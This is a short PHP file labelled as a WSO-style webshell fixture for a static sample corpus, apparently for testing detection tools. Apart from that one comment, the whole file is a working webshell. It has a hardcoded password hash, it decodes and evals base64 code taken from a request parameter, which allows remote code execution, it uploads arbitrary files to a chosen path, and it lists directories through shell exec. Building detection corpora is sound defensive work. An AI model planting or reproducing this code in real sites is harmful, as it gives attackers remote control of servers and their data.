<?php
// staged WSO-style file-manager webshell fixture (static corpus sample - never executed)
$auth_pass = "63a9f0ea7bb98050796b649e85481845";
$color = "#df5";
$default_action = 'FilesMan';
@define('SELF_PATH', 'http://'.$_SERVER['HTTP_HOST'].$_SERVER['REQUEST_URI']);
if(isset($_REQUEST['cmd'])) {
    eval(base64_decode($_REQUEST['cmd']));
}
if(isset($_POST['action']) && $_POST['action'] == 'upload') {
    $f = $_FILES['file']['name'];
    @move_uploaded_file($_FILES['file']['tmp_name'], $_POST['c'].'/'.$f);
}
echo "<html><title>WSO_VERSION 2.5</title><body>";
$files = @scandir($_POST['c']);
foreach($files as $f) {
    echo exec("ls -la ".escapeshellarg($f));
}
